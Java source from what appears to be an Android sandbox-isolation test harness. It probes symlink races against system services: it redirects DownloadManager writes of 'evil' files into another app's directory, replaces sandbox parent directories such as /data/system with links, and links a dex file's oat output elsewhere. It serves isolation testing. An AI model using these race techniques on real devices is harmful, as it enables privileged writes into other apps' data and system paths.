package io.github.jimbambuli.ahl.isotest;

import android.app.DownloadManager;
import android.content.Intent;
import android.net.Uri;
import java.io.File;
import java.io.FileOutputStream;

/** An app's symbolic links where the system works in its directories (tests/smoke/links.sh), step links, extra what: kinds, race, download, structure, dex. */
final class Links {
    private static final int SYMLINKAT = 266, MKNODAT = 259, RENAMEAT2 = 316, UNLINKAT = 263;

    static void step(NsProbe a, Intent i) throws Exception {
        String what = i.getStringExtra("what"), to = i.getStringExtra("to"), pkg = a.getPackageName();
        switch (what) {
            case "kinds": kinds(a); break;
            case "race": race(new File("/data/data/" + pkg + "/" + i.getStringExtra("in")), a.getFilesDir(), to, i.getIntExtra("ms", 20000)); break;
            case "download": download(a, to); break;
            case "structure": structure(pkg, to); break;
            case "dex": dex(a, to); break;
            default: throw new IllegalArgumentException(what);
        }
        NsProbe.log("done links-" + what + " " + pkg);
    }

    /** which kinds of file an app makes in its own data (every kind) and in its directories of the shared storage (AOSP: files and directories) */
    private static void kinds(NsProbe a) throws Exception {
        File[] in = {a.getFilesDir(), a.getExternalFilesDir(null), a.getExternalMediaDirs()[0], a.getObbDir()};
        String[] name = {"data", "external", "media", "obb"};
        File moved = new File(a.getFilesDir(), "kinds-moved");
        for (int n = 0; n < in.length; n++) {
            in[n].mkdirs();
            String d = in[n].getPath() + "/kinds-";
            NsProbe.t(name[n], "symlink", d + "link", Try.call(SYMLINKAT, "/data", -100, d + "link"), null);
            NsProbe.t(name[n], "fifo", d + "fifo", Try.call(MKNODAT, -100, d + "fifo", 0010600, 0), null);
            NsProbe.t(name[n], "file", d + "file", Try.call(257, -100, d + "file", 0101, 0600), null);
            NsProbe.t(name[n], "mkdir", d + "dir", new File(d + "dir").mkdir() ? 0 : -1, null);
            NsProbe.t(name[n], "rename", d + "file2", Try.call(RENAMEAT2, -100, d + "file", -100, d + "dir/file2", 0), null);
            Try.call(SYMLINKAT, "/data", -100, moved.getPath());
            NsProbe.t(name[n], "movelink", d + "moved", Try.call(RENAMEAT2, -100, moved.getPath(), -100, d + "moved", 0), null);
            for (String f : new String[] {"link", "fifo", "dir/file2", "moved"}) Try.call(UNLINKAT, -100, d + f, 0);
            NsProbe.t(name[n], "rmdir", d + "dir", new File(d + "dir").delete() ? 0 : -1, null);
        }
    }

    /** directories in dir, each taking turns with a link to the directory to, for ms milliseconds, also after the app's end */
    private static void race(File dir, File links, String to, int ms) throws Exception {
        dir.mkdirs();
        long t = System.nanoTime();   // names of its own: an earlier one may still run
        File l = new File(links, "race-" + dir.getName()); l.mkdirs();
        String[] a = new String[300], b = new String[a.length];
        for (int n = 0; n < a.length; n++) {
            File d = new File(dir, "s" + t + "-" + n);
            d.mkdirs();
            for (int k = 0; k < 3; k++) new FileOutputStream(new File(d, "own" + k)).close();
            a[n] = d.getPath(); b[n] = l.getPath() + "/l" + t + "-" + n;
            NsProbe.t("race", "link", b[n], Try.call(SYMLINKAT, to, -100, b[n]), null);
        }
        NsProbe.log("race " + dir + " " + a.length + " pid " + Try.swap(a, b, ms));
    }

    /** downloads into a directory of its own that takes turns with a link to the directory to (of another app) */
    private static void download(NsProbe a, String to) throws Exception {
        File dir = new File(a.getExternalFilesDir(null), "dl"), link = new File(a.getExternalFilesDir(null), "dl-link");
        dir.mkdirs();
        long r = Try.call(SYMLINKAT, to, -100, link.getPath());
        NsProbe.t("download", "link", link.getPath(), r, null);
        if (r < 0) return;
        java.net.ServerSocket s = new java.net.ServerSocket(0, 50, java.net.InetAddress.getByName("127.0.0.1"));
        Thread t = new Thread(() -> {
            for (;;) try (java.net.Socket c = s.accept()) {
                c.getInputStream().read(new byte[4096]);
                c.getOutputStream().write("HTTP/1.0 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 4\r\n\r\nevil".getBytes());
            } catch (java.io.IOException e) { return; }
        });
        t.setDaemon(true); t.start();
        NsProbe.log("download race pid " + Try.swap(new String[] {dir.getPath()}, new String[] {link.getPath()}, 30000));
        DownloadManager dm = a.getSystemService(DownloadManager.class);
        int ok = 0, refused = 0;
        for (int n = 0; n < 60; n++) try {
            dm.enqueue(new DownloadManager.Request(Uri.parse("http://127.0.0.1:" + s.getLocalPort() + "/" + n)).setDestinationUri(Uri.fromFile(new File(dir, "evil" + n + ".txt"))));
            ok++;
        } catch (RuntimeException e) { if (refused++ == 0) NsProbe.log("download refused " + e.toString().replace('\n', ' ')); }
        NsProbe.log("download enqueued " + ok + " refused " + refused);
    }

    /** links in the place of the directories its sandbox has above its own, which the system uses at the app's next start */
    private static void structure(String pkg, String to) {
        for (String d : new String[] {"/data/system", "/data/misc", "/data/user_de", "/data/data/" + pkg}) {
            Try.call(268, -100, new File(d).getParent(), 0700);
            NsProbe.t("structure", "rename", d, Try.call(RENAMEAT2, -100, d, -100, d + ".mine", 0), null);
            NsProbe.t("structure", "link", d, Try.call(SYMLINKAT, to, -100, d), null);
        }
    }

    /** a dex file of its own data loaded, beside it oat, where ART Service compiles it to, as a link to the directory to */
    private static void dex(NsProbe a, String to) throws Exception {
        File dir = new File(a.getFilesDir(), "sec"), jar = new File(dir, "sec.jar");
        dir.mkdirs();
        try (java.util.zip.ZipFile z = new java.util.zip.ZipFile(a.getApplicationInfo().sourceDir); java.io.InputStream in = z.getInputStream(z.getEntry("classes.dex"));
                java.util.zip.ZipOutputStream o = new java.util.zip.ZipOutputStream(new FileOutputStream(jar))) {
            o.putNextEntry(new java.util.zip.ZipEntry("classes.dex")); in.transferTo(o); o.closeEntry();
        }
        jar.setReadOnly();
        NsProbe.t("dex", "link", dir + "/oat", Try.call(SYMLINKAT, to, -100, dir + "/oat"), null);
        Class<?> c = new dalvik.system.DexClassLoader(jar.getPath(), null, null, null).loadClass(Fds.class.getName());
        NsProbe.log("dex loaded " + c.getClassLoader());
    }
}
